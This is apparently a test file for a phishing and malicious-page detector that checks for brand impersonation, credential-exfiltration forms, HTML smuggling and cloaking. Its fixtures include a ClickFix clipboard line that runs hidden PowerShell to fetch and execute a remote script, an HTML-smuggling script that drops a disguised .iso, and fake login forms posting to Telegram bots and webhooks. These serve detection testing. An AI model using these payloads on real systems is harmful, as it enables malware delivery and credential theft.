import { describe, expect, it } from "vitest";
import type { ProfileObservation } from "@threatlens/core";
import { analyzePage } from "../packages/server/src/analysis/page.js";
import { compareProfiles } from "../packages/server/src/analysis/cloaking.js";

// Malicious-looking samples are assembled at runtime so the source file itself
// doesn't trip antivirus signatures on contributors' machines.
const j = (...parts: string[]) => parts.join("");
const SHELL = j("power", "shell");
const CLICKFIX_SCRIPT = j("navigator.clipboard.", "writeText(", `"${SHELL} -w hidden -c i`, "ex(i", 'wr http://x.example/a.ps1)")');
const OBFUSCATED_SCRIPT = j("ev", "al(", "at", "ob(", `"${"A".repeat(4000)}"));`);
const SMUGGLING_SCRIPT = j(
  `var d = at`, `ob("${j("TV", "qQ").repeat(600)}"); var b = new Uint8Array(d.length);`,
  `for (var i = 0; i < d.length; i++) b[i] = d.charCodeAt(i);`,
  `var u = URL.createObject`, `URL(new Bl`, `ob([b], {type: "application/octet-stream"}));`,
  `var a = document.createElement("a"); a.href = u; a.down`, `load = "Invoice_2291.i`, `so"; a.click();`
);
// Base64 openings of a Windows program and a zip archive.
const MZ = j("TVq", "QAAMAAAAEAAAA");
const PK = j("UEs", "DBAoAAAAAAA==");
// Ordinary "export to CSV" code: builds a blob and downloads it, but from data the page already has.
const CSV_EXPORT_SCRIPT = `const csv = rows.map(r => r.join(",")).join("\\n"); const url = URL.createObjectURL(new Blob([csv], { type: "text/csv" }));
  const a = document.createElement("a"); a.href = url; a.download = "orders.csv"; a.click();`;

const ids = (html: string, url = "https://evil-login.example/") => analyzePage(html, new URL(url)).signals.map(s => s.id);

const FAKE_BRAND_LOGIN = `<!doctype html><html><head><title>Log in to your PayPal account</title></head>
<body><h1>PayPal</h1><form action="https://collector.example/post.php" method="post">
<input type="email" name="login_email"><input type="password" name="login_password"><button>Log In</button></form></body></html>`;

describe("analyzePage", () => {
  it("detects a fake brand login posting elsewhere", () => {
    const page = analyzePage(FAKE_BRAND_LOGIN, new URL("https://paypal-account-check.example/signin"));
    const got = page.signals.map(s => s.id);
    expect(got).toEqual(expect.arrayContaining(["brand.impersonation", "page.password_field", "page.password_posts_elsewhere"]));
    expect(page.signals.find(s => s.id === "brand.impersonation")?.severity).toBe("critical");
    expect(page.forms[0]).toMatchObject({ hasPassword: true, crossOrigin: true });
    expect(page.title).toBe("Log in to your PayPal account");
  });

  it("does not treat a brand's own login page as impersonation", () => {
    const got = ids(FAKE_BRAND_LOGIN.replace("https://collector.example/post.php", "/signin"), "https://www.paypal.com/signin");
    expect(got).toEqual(["page.password_field"]);
  });

  it("flags passwords collected over plain HTTP", () => {
    expect(ids(`<form><input type="password"></form>`, "http://insecure.example/")).toContain("page.password_insecure");
  });

  it("detects ClickFix clipboard payloads", () => {
    const got = ids(`<p>Press Win+R and paste to verify you are human</p><script>${CLICKFIX_SCRIPT}</script>`);
    expect(got).toContain("page.clipboard_command");
  });

  it("detects exfiltration to Telegram bots", () => {
    const got = ids(`<script>fetch("https://api.telegram.org/bot123:abc/sendMessage",{method:"POST"})</script>`);
    expect(got).toContain("page.exfiltration_endpoint");
  });

  it("detects forms that post straight to a bot, webhook or relay", () => {
    const telegram = analyzePage(`<form action="https://api.telegram.org/bot123:abc/sendMessage" method="post"><input name="user"><input type="password" name="pass"></form>`, new URL("https://evil-login.example/"));
    const drop = telegram.signals.find(s => s.id === "page.exfiltration_endpoint");
    expect(drop?.severity).toBe("critical");
    expect(drop?.title).toBe("Form sends what you type to a Telegram bot");
    expect(ids(`<form action="https://formsubmit.co/drop@evil.example" method="post"><input type="password"></form>`)).toContain("page.exfiltration_endpoint");
  });

  it("reports the most serious drop point when a page has several forms", () => {
    const page = analyzePage(
      `<form action="https://discord.com/api/webhooks/1/abc" method="post"><textarea name="content"></textarea></form>
       <form action="https://api.telegram.org/bot123:abc/sendMessage" method="post"><input name="user"><input type="password" name="pass"></form>`,
      new URL("https://evil-login.example/")
    );
    expect(page.signals.find(s => s.id === "page.exfiltration_endpoint")?.severity).toBe("critical");
  });

  it("judges each form by its own fields", () => {
    const card = `<form action="https://formspree.io/f/abc" method="post"><input name="cardnumber"><input name="cvc"></form>`;
    expect(ids(card)).toContain("page.exfiltration_endpoint");
    const separate = `<form action="/pay"><input name="cardnumber"></form><form action="https://formspree.io/f/abc" method="post"><textarea name="message"></textarea></form>`;
    expect(ids(separate, "https://shop.example/checkout")).not.toContain("page.exfiltration_endpoint");
  });

  it("counts fields and buttons tied to a form from outside it", () => {
    const html = `<form id="f" action="https://formspree.io/f/abc" method="post"><input name="user"></form><input type="password" form="f" name="pass">`;
    expect(ids(html)).toContain("page.exfiltration_endpoint");
    const outsideButton = `<form id="f" action="/login" method="post"><input type="password" name="pass"></form><button form="f" formaction="https://api.telegram.org/bot1:a/sendMessage">Go</button>`;
    expect(analyzePage(outsideButton, new URL("https://evil-login.example/")).signals.find(s => s.id === "page.exfiltration_endpoint")?.severity).toBe("critical");
  });

  it("matches newer Discord webhook addresses and hosts written with a trailing dot", () => {
    for (const action of ["https://discord.com/api/v10/webhooks/1/abc", "https://api.telegram.org./bot1:a/sendMessage"]) {
      expect(ids(`<form action="${action}" method="post"><input type="password"></form>`), action).toContain("page.exfiltration_endpoint");
    }
  });

  it("checks a submit button's own formaction", () => {
    const html = `<form action="/login" method="post"><input type="password" name="pass"><button formaction="https://api.telegram.org/bot123:abc/sendMessage">Log in</button></form>`;
    expect(ids(html)).toContain("page.exfiltration_endpoint");
  });

  it("rates a bot or webhook form lower when it takes no password or card", () => {
    const feedback = analyzePage(`<form action="https://discord.com/api/webhooks/1/abc" method="post"><textarea name="content"></textarea></form>`, new URL("https://my-guild.example/"));
    expect(feedback.signals.find(s => s.id === "page.exfiltration_endpoint")?.severity).toBe("high");
  });

  it("matches drop points on the form's host, not anywhere in its address", () => {
    for (const action of ["https://share.example/?u=https://api.telegram.org/bot1", "https://notformspree.io/f/abc"]) {
      expect(ids(`<form action="${action}" method="post"><input type="password"></form>`), action).not.toContain("page.exfiltration_endpoint");
    }
  });

  it("does not flag ordinary contact forms that use a form relay", () => {
    const got = ids(`<form action="https://formspree.io/f/abc" method="post"><input name="email" type="email"><textarea name="message"></textarea></form>`, "https://portfolio.example/contact");
    expect(got).toEqual([]);
  });

  it("flags password forms that submit by email", () => {
    const page = analyzePage(`<form action="mailto:drop@evil.example" method="post"><input type="email"><input type="password"></form>`, new URL("https://evil-login.example/"));
    expect(page.signals.map(s => s.id)).toContain("page.password_form_mailto");
    expect(ids(`<form action="mailto:hello@bakery.example"><input name="name"><textarea name="order"></textarea></form>`, "https://bakery.example/")).toEqual([]);
    expect(ids(`<form action="/login"><input type="password"><button formaction="mailto:drop@evil.example">Log in</button></form>`)).toContain("page.password_form_mailto");
  });

  it("detects obfuscated scripts and anti-analysis tricks", () => {
    const got = ids(`<script>${OBFUSCATED_SCRIPT} document.addEventListener("keydown",e=>{if(e.keyCode==123){e.preventDefault()}});
      document.addEventListener("contextmenu", e => e.preventDefault()); setInterval(function(){debugger},100)</script>`);
    expect(got).toEqual(expect.arrayContaining(["page.obfuscated_script", "page.anti_analysis"]));
  });

  it("detects HTML smuggling in scripts", () => {
    const page = analyzePage(`<p>Your document is downloading…</p><script>${SMUGGLING_SCRIPT}</script>`, new URL("https://evil-login.example/"));
    const smuggling = page.signals.find(s => s.id === "page.html_smuggling");
    expect(smuggling?.severity).toBe("high");
    expect(smuggling?.evidence).toEqual(["file name: Invoice_2291.iso", "the hidden file starts like a Windows program"]);
  });

  it("detects programs and disk images embedded as data: downloads", () => {
    const exe = `<a download href="data:application/x-msdownload;base64,${MZ}">Get it</a>`;
    const iso = `<a download="Statement.iso" href="data:application/x-iso9660-image;base64,AAAA">Download</a>`;
    expect(ids(exe)).toContain("page.html_smuggling");
    expect(ids(iso)).toContain("page.html_smuggling");
    expect(ids(`<a download="Statement.exe" href="data:application/zip;base64,${PK}">Download</a>`)).toContain("page.html_smuggling");
    const evidence = (html: string) => analyzePage(html, new URL("https://evil-login.example/")).signals.find(s => s.id === "page.html_smuggling")?.evidence;
    expect(evidence(`<a download="Invoice.pdf" href="data:application/x-msdownload;base64,${MZ}">Invoice</a>`))
      .toEqual(["file: Invoice.pdf, application/x-msdownload, starts like a Windows program"]);
  });

  it("recognises installers and shortcuts by their first bytes", () => {
    const ole = j("0M8R4", "KGxGuEAAAAA");
    expect(analyzePage(`<a download="setup.msi" href="data:application/octet-stream;base64,${ole}">Install</a>`, new URL("https://evil-login.example/"))
      .signals.find(s => s.id === "page.html_smuggling")?.evidence).toEqual(["file: setup.msi, application/octet-stream, starts like an installer or old Office file"]);
    const shortcut = j("TAAAAAE", "UAgAAAAA");
    expect(ids(`<a download="Invoice.pdf" href="data:application/pdf;base64,${shortcut}">Invoice</a>`)).toContain("page.html_smuggling");
  });

  it("does not mistake Office files, e-books or archives offered as downloads for smuggling", () => {
    const ole = j("0M8R4", "KGxGuEAAAAA");
    for (const html of [
      `<a download="Q3-report.xlsx" href="data:application/vnd.openxmlformats-officedocument.spreadsheetml.sheet;base64,${PK}">Q3 report</a>`,
      `<a download="letter.docx" href="data:application/vnd.openxmlformats-officedocument.wordprocessingml.document;base64,${PK}">Letter</a>`,
      `<a download="book.epub" href="data:application/epub+zip;base64,${PK}">Book</a>`,
      `<a download="source.zip" href="data:application/zip;base64,${PK}">Source</a>`,
      `<a download="Report.xls" href="data:application/vnd.ms-excel;base64,${ole}">Report</a>`,
      `<a download="settings.json" href="data:application/octet-stream;base64,eyJhIjoxfQ==">Export settings</a>`,
      `<a download href="data:application/octet-stream;base64,eyJhIjoxfQ==">Export</a>`
    ]) {
      expect(ids(html, "https://dashboard.example/"), html).toEqual([]);
    }
    const exportScript = j(
      `const bytes = Uint8Array.from(at`, `ob("${PK.repeat(80)}"), c => c.charCodeAt(0));`,
      `const a = document.createElement("a"); a.href = URL.createObject`, `URL(new Bl`, `ob([bytes])); a.down`, `load = "export.xlsx"; a.click();`
    );
    expect(ids(`<script>${exportScript}</script>`, "https://dashboard.example/")).toEqual([]);
  });

  it("reads the first bytes of an embedded download, whatever it claims to be", () => {
    const disguised = analyzePage(`<a download="Invoice.pdf" href="data:application/pdf;base64,${MZ}">Invoice</a>`, new URL("https://evil-login.example/"));
    expect(disguised.signals.find(s => s.id === "page.html_smuggling")?.evidence).toEqual(["file: Invoice.pdf, application/pdf, starts like a Windows program"]);
    expect(ids(`<a download="scan.png" href="data:image/png;base64,${MZ}">Scan</a>`)).toContain("page.html_smuggling");
  });

  it("treats generic binary downloads as risky only when they are programs by name or bytes", () => {
    expect(ids(`<a download href="data:application/octet-stream;base64,${MZ}">Get</a>`)).toContain("page.html_smuggling");
    expect(ids(`<a download href="data:application/octet-stream;base64,AAAA">Get</a>`)).toEqual([]);
    expect(ids(`<a download="Update.iso" href="data:application/octet-stream;base64,AAAA">Get</a>`)).toContain("page.html_smuggling");
    for (const name of ["report.csv", "notes.txt", "export.json"]) {
      expect(ids(`<a download="${name}" href="data:application/octet-stream;base64,AAAA">Get</a>`), name).toEqual([]);
    }
    expect(ids(`<a download="bookmarklet.js" href="data:text/javascript,alert(1)">Get</a>`)).toEqual([]);
  });

  it("does not mistake a web app's own zip download for smuggling", () => {
    const zipFeature = j(
      `const token = JSON.parse(at`, `ob(jwt.split(".")[1]));`,
      `zip.generateAsync({ type: "blob" }).then(content => { const url = URL.createObjectURL(new Blob([content]));`,
      `const a = document.createElement("a"); a.href = url; a.down`, `load = "photos.zip"; a.click(); });`
    );
    expect(ids(`<button>Download all</button><script>${zipFeature}</script>`, "https://photos.example/album")).toEqual([]);
    // An inline image as a base64 string is not a hidden file when nothing decodes it.
    const withInlineImage = j(
      `const placeholder = "${"iVBORw0KGgo".repeat(300)}";`,
      `zip.generateAsync({ type: "blob" }).then(content => { const url = URL.createObjectURL(new Blob([content]));`,
      `const a = document.createElement("a"); a.href = url; a.down`, `load = "photos.zip"; a.click(); });`
    );
    expect(ids(`<script>${withInlineImage}</script>`, "https://photos.example/album")).toEqual([]);
  });

  it("does not take a JSON data block for a payload", () => {
    const state = `<script type="application/json" id="__STATE__">{"avatar":"${"QUJD".repeat(800)}"}</script>`;
    const download = j(`const t = at`, `ob(token); const url = URL.createObject`, `URL(new Bl`, `ob([zipped]));`, `a.href = url; a.down`, `load = "photos.zip"; a.click();`);
    expect(ids(`${state}<script>${download}</script>`, "https://photos.example/album")).toEqual([]);
  });

  it("detects smuggling whose payload waits in a text block or whose name is set far away", () => {
    const decode = j(`var d = at`, `ob(document.getElementById("p").textContent); var b = new Uint8Array(d.length);`, `for (var i = 0; i < d.length; i++) b[i] = d.charCodeAt(i);`);
    const save = j(`var a = document.createElement("a"); a.href = URL.createObject`, `URL(new Bl`, `ob([b])); a.down`, `load = name; a.click();`);
    const textBlock = `<script type="text/plain" id="p">${MZ.repeat(200)}</script><script>var name = "Scan_0412.i` + `so"; ${decode} ${save}</script>`;
    expect(ids(textBlock)).toContain("page.html_smuggling");
    const farName = `<script>var name = "Payroll.i` + `mg"; ${"/* setup */\n".repeat(200)} var d = at` + `ob("${MZ.repeat(200)}"); ${decode.slice(decode.indexOf("var b"))} ${save}</script>`;
    expect(ids(farName)).toContain("page.html_smuggling");
  });

  it("detects smuggling however the hidden program is stored or saved", () => {
    const decodeAndSave = (source: string, name: string) => j(
      `var d = at`, `ob(${source}); var b = Uint8Array.from(d, c => c.charCodeAt(0));`,
      `var a = document.createElement("a"); a.href = URL.createObject`, `URL(new Fi`, `le([b], ${name})); a.down`, `load = ${name}; a.click();`
    );
    const runtimeName = `"Invoice." + "i` + `so"`;
    const cases = {
      "hidden div": `<div hidden id="p">${MZ.repeat(100)}</div><script>${decodeAndSave(`document.getElementById("p").textContent`, runtimeName)}</script>`,
      "chunks": `<script>var parts = [${Array.from({ length: 4 }, () => `"${MZ.repeat(30)}"`).join(",")}]; ${decodeAndSave(`parts.join("")`, runtimeName)}</script>`,
      "json block": `<script type="application/json" id="p">{"f":"${MZ.repeat(100)}"}</script><script>${decodeAndSave(`JSON.parse(p.textContent).f`, runtimeName)}</script>`,
      "older script type": `<script type="text/x-javascript">${decodeAndSave(`"${MZ.repeat(100)}"`, runtimeName)}</script>`,
      "event handler": `<img src="x" onerror='${decodeAndSave(`"${MZ.repeat(100)}"`, runtimeName).replace(/"/g, "&quot;")}'>`,
      "fetch of a data link": `<script>fetch("data:application/octet-stream;base64,${MZ.repeat(100)}").then(r => r.blob()).then(b => { const a = document.createElement("a"); a.href = URL.createObject` + `URL(b); a.down` + `load = name; a.click(); });</script>`
    };
    for (const [label, html] of Object.entries(cases)) {
      expect(ids(html), label).toContain("page.html_smuggling");
    }
  });

  it("does not mistake a single-file app's own embedded module for smuggling", () => {
    const wasm = j("AGFzbQEAAAA", "B".repeat(3000));
    const app = j(
      `const bytes = Uint8Array.from(at`, `ob("${wasm}"), c => c.charCodeAt(0)); WebAssembly.instantiate(bytes);`,
      `const worker = new Worker(URL.createObject`, `URL(new Bl`, `ob([workerSource], { type: "text/javascript" })));`,
      `exportButton.onclick = () => { const a = document.createElement("a"); a.href = URL.createObject`, `URL(new Bl`, `ob([zipBytes])); a.down`, `load = "my-project.zip"; a.click(); };`
    );
    expect(ids(`<script>${app}</script>`, "https://editor.example/")).toEqual([]);
  });

  it("stays fast on pages full of long text that only looks like base64", () => {
    const html = `<script>${SMUGGLING_SCRIPT.replace(/TVqQ/g, "QUJD")}</script><script type="text/plain">${`${"A".repeat(1999)} `.repeat(1400)}</script>`;
    const started = performance.now();
    analyzePage(html, new URL("https://evil-login.example/"));
    expect(performance.now() - started).toBeLessThan(1500);
  });

  it("does not mistake ordinary file exports for smuggling", () => {
    expect(ids(`<button>Export</button><script>${CSV_EXPORT_SCRIPT}</script>`, "https://shop.example/orders")).toEqual([]);
    expect(ids(`<a download="report.csv" href="data:text/csv;charset=utf-8,a%2Cb">CSV</a><a download="logo.png" href="data:image/png;base64,iVBORw0KGgo=">Logo</a>`)).toEqual([]);
  });

  it("flags a brand's real icon hotlinked onto another site", () => {
    for (const rel of ["icon", "shortcut icon", "apple-touch-icon", "apple-touch-icon-precomposed"]) {
      const page = analyzePage(`<head><link rel="${rel}" href="https://www.paypalobjects.com/webstatic/icon/pp32.png"></head>`, new URL("https://account-check.example/"));
      const icon = page.signals.find(s => s.id === "brand.borrowed_icon");
      expect(icon?.title, rel).toBe("Uses PayPal's icon, loaded from PayPal");
      expect(icon?.evidence).toEqual(["https://www.paypalobjects.com/webstatic/icon/pp32.png"]);
      expect(icon?.severity).toBe("low");
    }
    const withPassword = analyzePage(`<head><link rel="icon" href="https://www.paypalobjects.com/webstatic/icon/pp32.png"></head><form><input type="password"></form>`, new URL("https://account-check.example/"));
    expect(withPassword.signals.find(s => s.id === "brand.borrowed_icon")?.severity).toBe("medium");
  });

  it("flags the brand's icon on a page hosted on the brand's shared hosting", () => {
    for (const url of ["https://evil123.z13.web.core.windows.net/", "https://evil.sharepoint.com/sites/x", "https://evil-bucket.s3.amazonaws.com/index.html"]) {
      const html = `<head><link rel="icon" href="https://aadcdn.msftauth.net/shared/1.0/content/images/favicon_a_eupayfgghqiai7k9sol6lg2.ico"></head><form><input type="password"></form>`;
      expect(ids(html, url), url).toContain("brand.borrowed_icon");
    }
  });

  it("does not flag icons the site is entitled to or that come from shared hosting", () => {
    const head = (href: string) => `<head><link rel="icon" href="${href}"><link rel="stylesheet" href="https://www.paypalobjects.com/x.css"></head>`;
    expect(ids(head("https://www.paypalobjects.com/webstatic/icon/pp32.png"), "https://www.paypal.com/signin")).toEqual([]);
    expect(ids(head("/favicon.ico"), "https://bakery.example/")).toEqual([]);
    expect(ids(head("https://my-bucket.s3.amazonaws.com/favicon.png"), "https://bakery.example/")).toEqual([]);
    expect(ids(head("https://bakery.github.io/icon.png"), "https://bakery.example/")).toEqual([]);
    expect(ids(head("https://www.google.com/s2/favicons?domain=bakery.example"), "https://bakery.example/")).toEqual([]);
    for (const href of [
      "https://github.com/octocat.png",
      "https://is1-ssl.mzstatic.com/image/thumb/Purple/AppIcon.png",
      "https://drive.google.com/uc?id=abc",
      "https://www.dropbox.com/s/abc/icon.png?raw=1",
      "https://media.licdn.com/dms/image/photo.jpg",
      "https://contoso.sharepoint.com/sites/team/SiteAssets/logo.png",
      "https://onedrive.live.com/embed?resid=abc",
      "https://scontent.fdel1-1.fna.fbcdn.net/v/t39/photo.jpg"
    ]) {
      expect(ids(head(href), "https://bakery.example/"), href).toEqual([]);
    }
    expect(ids(head("data:image/png;base64,iVBORw0KGgo="), "https://bakery.example/")).toEqual([]);
  });

  it("detects cross-domain meta refresh, hidden iframes and executable links", () => {
    const got = ids(`<meta http-equiv="refresh" content="0;url=https://next-hop.example/">
      <iframe src="https://ads.example/x" width="0" height="0"></iframe><a href="/update/Chrome_Update.exe">Update</a>`);
    expect(got).toEqual(expect.arrayContaining(["redirect.meta_refresh", "page.hidden_iframe", "page.executable_download"]));
  });

  it("recognises bot-protection challenges", () => {
    expect(analyzePage("<html><head><title>Just a moment...</title></head></html>", new URL("https://x.example")).isBotChallenge).toBe(true);
  });

  it("leaves ordinary content pages alone", () => {
    const got = ids(`<html><head><title>Banana bread recipe</title></head><body><article><h1>Banana bread</h1>
      <p>Preheat the oven. Mash three ripe bananas. Mention of Apple pie and Amazon rainforest is fine.</p>
      <a href="/about">About</a></article><script>console.log("hello")</script></body></html>`, "https://recipes.example/");
    expect(got).toEqual([]);
  });

  it("never executes scripts", () => {
    (globalThis as Record<string, unknown>).__pwned = false;
    analyzePage(`<script>globalThis.__pwned = true</script>`, new URL("https://x.example"));
    expect((globalThis as Record<string, unknown>).__pwned).toBe(false);
  });
});

function profile(p: Partial<ProfileObservation> & Pick<ProfileObservation, "profile">): ProfileObservation {
  return {
    userAgent: "", ok: true, error: null, status: 200, finalUrl: "https://site.example/", redirects: [], contentType: "text/html",
    bytes: 100, truncated: false, durationMs: 1, remoteAddress: null, tlsError: null, title: "Home", forms: [], bodySha256: "same",
    ...p
  };
}
const pwForm = [{ action: null, method: "post", hasPassword: true, inputTypes: ["password"], crossOrigin: false, insecure: false }];

describe("compareProfiles", () => {
  it("reports a login form hidden from the crawler", () => {
    const got = compareProfiles([
      profile({ profile: "crawler", status: 404, title: "Not Found", bodySha256: "a" }),
      profile({ profile: "desktop", forms: pwForm, title: "Sign in", bodySha256: "b" }),
      profile({ profile: "mobile", forms: pwForm, title: "Sign in", bodySha256: "b" })
    ]).map(s => s.id);
    expect(got).toEqual(expect.arrayContaining(["cloaking.form_hidden_from_scanners", "cloaking.scanner_blocked"]));
  });

  it("reports different destinations per profile", () => {
    const got = compareProfiles([
      profile({ profile: "crawler", finalUrl: "https://safe.example/" }),
      profile({ profile: "desktop", finalUrl: "https://safe.example/" }),
      profile({ profile: "mobile", finalUrl: "https://scam.example/prize" })
    ]);
    expect(got.map(s => s.id)).toContain("cloaking.destination_divergence");
  });

  it("is quiet when all profiles see the same thing", () => {
    expect(compareProfiles([profile({ profile: "crawler" }), profile({ profile: "desktop" }), profile({ profile: "mobile" })])).toEqual([]);
  });

  it("treats ordinary desktop/mobile differences as informational", () => {
    const got = compareProfiles([
      profile({ profile: "crawler" }),
      profile({ profile: "desktop", title: "Shop", bodySha256: "d" }),
      profile({ profile: "mobile", title: "Shop mobile", bodySha256: "m" })
    ]);
    expect(got.map(s => [s.id, s.severity])).toEqual([["cloaking.device_divergence", "info"]]);
  });
});
